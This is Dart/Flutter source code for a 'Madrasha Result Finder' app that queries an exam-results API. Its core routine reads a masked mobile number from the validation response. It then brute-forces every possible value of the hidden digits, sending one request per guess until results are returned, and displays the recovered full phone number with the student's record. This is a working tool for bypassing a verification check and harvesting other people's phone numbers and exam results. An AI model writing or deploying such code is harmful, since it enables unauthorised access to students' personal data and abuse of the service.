import 'dart:async';
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;

void main() => runApp(const WifaqApp());

const String apiBase = 'https://api.wifaqresult.com';

class WifaqApp extends StatelessWidget {
  const WifaqApp({super.key});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Madrasha Result Finder',
      debugShowCheckedModeBanner: false,
      theme: ThemeData(
        colorSchemeSeed: Colors.teal,
        useMaterial3: true,
        brightness: Brightness.light,
      ),
      darkTheme: ThemeData(
        colorSchemeSeed: Colors.teal,
        useMaterial3: true,
        brightness: Brightness.dark,
      ),
      home: const FinderPage(),
    );
  }
}

class FinderPage extends StatefulWidget {
  const FinderPage({super.key});

  @override
  State<FinderPage> createState() => _FinderPageState();
}

class _FinderPageState extends State<FinderPage> {
  final _melhaq = TextEditingController();
  final _class = TextEditingController();
  final _years = TextEditingController();

  bool _running = false;
  bool _cancel = false;
  double _progress = 0;
  String _status = '';
  String _result = '';
  Color _resultColor = Colors.grey;

  @override
  void dispose() {
    _melhaq.dispose();
    _class.dispose();
    _years.dispose();
    super.dispose();
  }

  void _log(String s) => setState(() => _status = s);

  // Does a result response carry real data?
  bool _hasData(dynamic body) {
    if (body is! Map) return false;
    final data = body['data'];
    if (data == null) return false;
    if (data is List) return data.isNotEmpty;
    if (data is String) return data.trim().isNotEmpty;
    if (data is Map) return data.isNotEmpty;
    return true;
  }

  Future<dynamic> _getJson(Uri url) async {
    try {
      final r = await http.get(url).timeout(const Duration(seconds: 20));
      if (r.statusCode < 200 || r.statusCode >= 300) return null;
      return jsonDecode(r.body);
    } catch (_) {
      return null;
    }
  }

  Future<dynamic> _getResult(String melhaq, String cls, String years,
      {String? mobile}) {
    final q = {
      'melhaq': melhaq,
      'class': cls,
      'years': years,
      if (mobile != null) 'mobile': mobile,
    };
    final url = Uri.parse('$apiBase/madrasha-result')
        .replace(queryParameters: q);
    return _getJson(url);
  }

  Future<void> _run() async {
    final melhaq = _melhaq.text.trim();
    final cls = _class.text.trim();
    final years = _years.text.trim();

    if (melhaq.isEmpty || cls.isEmpty || years.isEmpty) {
      setState(() {
        _result = 'Fill in melhaq, class and year first.';
        _resultColor = Colors.orange;
      });
      return;
    }

    setState(() {
      _running = true;
      _cancel = false;
      _progress = 0;
      _result = '';
      _status = 'Checking validation...';
    });

    try {
      // Step 1: validation
      final vUrl = Uri.parse('$apiBase/madrasha-validation').replace(
        queryParameters: {'melhaq': melhaq, 'class': cls, 'years': years},
      );
      final validation = await _getJson(vUrl);
      if (validation == null) {
        _finish('Could not reach the validation API.', Colors.red);
        return;
      }

      // Look for a masked mobile prefix anywhere in the response.
      final text = jsonEncode(validation);
      final m = RegExp(r'([0-9]{6,})(X+)').firstMatch(text);

      // Case A: no mobile required -> fetch result directly.
      if (m == null) {
        _log('No mobile number required. Fetching result...');
        final resp = await _getResult(melhaq, cls, years);
        if (_hasData(resp)) {
          _finish('SUCCESS\n\n${_pretty(resp)}', Colors.green);
        } else {
          _finish('No result found.\n\nValidation response:\n$text',
              Colors.red);
        }
        return;
      }

      // Case B: brute-force the masked digits.
      final prefix = m.group(1)!;
      final maskLen = m.group(2)!.length;
      final maxN = _pow10(maskLen) - 1;
      _log('Prefix ${prefix}${'X' * maskLen}. Trying 0 - $maxN ...');

      for (int i = 0; i <= maxN; i++) {
        if (_cancel) {
          _finish('Cancelled.', Colors.orange);
          return;
        }
        final suffix = i.toString().padLeft(maskLen, '0');
        final mobile = '$prefix$suffix';
        setState(() {
          _progress = (i + 1) / (maxN + 1);
          _status = 'Trying $mobile ...';
        });

        final resp = await _getResult(melhaq, cls, years, mobile: mobile);
        if (_hasData(resp)) {
          _finish(
            'SUCCESS\n\nFull mobile: $mobile\nLast $maskLen digits: $suffix'
            '\n\n${_pretty(resp)}',
            Colors.green,
          );
          return;
        }
      }

      _finish('No matching mobile number found.', Colors.red);
    } finally {
      if (mounted && _running) setState(() => _running = false);
    }
  }

  int _pow10(int n) {
    var r = 1;
    for (var i = 0; i < n; i++) {
      r *= 10;
    }
    return r;
  }

  String _pretty(dynamic obj) {
    try {
      return const JsonEncoder.withIndent('  ').convert(obj);
    } catch (_) {
      return obj.toString();
    }
  }

  void _finish(String msg, Color color) {
    if (!mounted) return;
    setState(() {
      _running = false;
      _status = '';
      _result = msg;
      _resultColor = color;
    });
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      appBar: AppBar(
        title: const Text('Madrasha Result Finder'),
        centerTitle: true,
      ),
      body: Center(
        child: ConstrainedBox(
          constraints: const BoxConstraints(maxWidth: 520),
          child: ListView(
            padding: const EdgeInsets.all(20),
            children: [
              _field(_melhaq, 'Melhaq', 'e.g. g-1/1473'),
              const SizedBox(height: 12),
              _field(_class, 'Class', 'e.g. 5',
                  keyboard: TextInputType.number),
              const SizedBox(height: 12),
              _field(_years, 'Year', 'e.g. 2025',
                  keyboard: TextInputType.number),
              const SizedBox(height: 20),
              Row(
                children: [
                  Expanded(
                    child: FilledButton.icon(
                      onPressed: _running ? null : _run,
                      icon: const Icon(Icons.search),
                      label: const Text('Find Result'),
                    ),
                  ),
                  if (_running) ...[
                    const SizedBox(width: 12),
                    OutlinedButton(
                      onPressed: () => setState(() => _cancel = true),
                      child: const Text('Cancel'),
                    ),
                  ],
                ],
              ),
              const SizedBox(height: 20),
              if (_running) ...[
                LinearProgressIndicator(
                    value: _progress == 0 ? null : _progress),
                const SizedBox(height: 8),
                Text(_status, style: Theme.of(context).textTheme.bodySmall),
              ],
              if (_result.isNotEmpty)
                Card(
                  color: _resultColor.withValues(alpha: 0.12),
                  child: Padding(
                    padding: const EdgeInsets.all(14),
                    child: SelectableText(
                      _result,
                      style: TextStyle(
                        fontFamily: 'monospace',
                        color: _resultColor,
                      ),
                    ),
                  ),
                ),
            ],
          ),
        ),
      ),
    );
  }

  Widget _field(TextEditingController c, String label, String hint,
      {TextInputType? keyboard}) {
    return TextField(
      controller: c,
      keyboardType: keyboard,
      decoration: InputDecoration(
        labelText: label,
        hintText: hint,
        border: const OutlineInputBorder(),
      ),
    );
  }
}
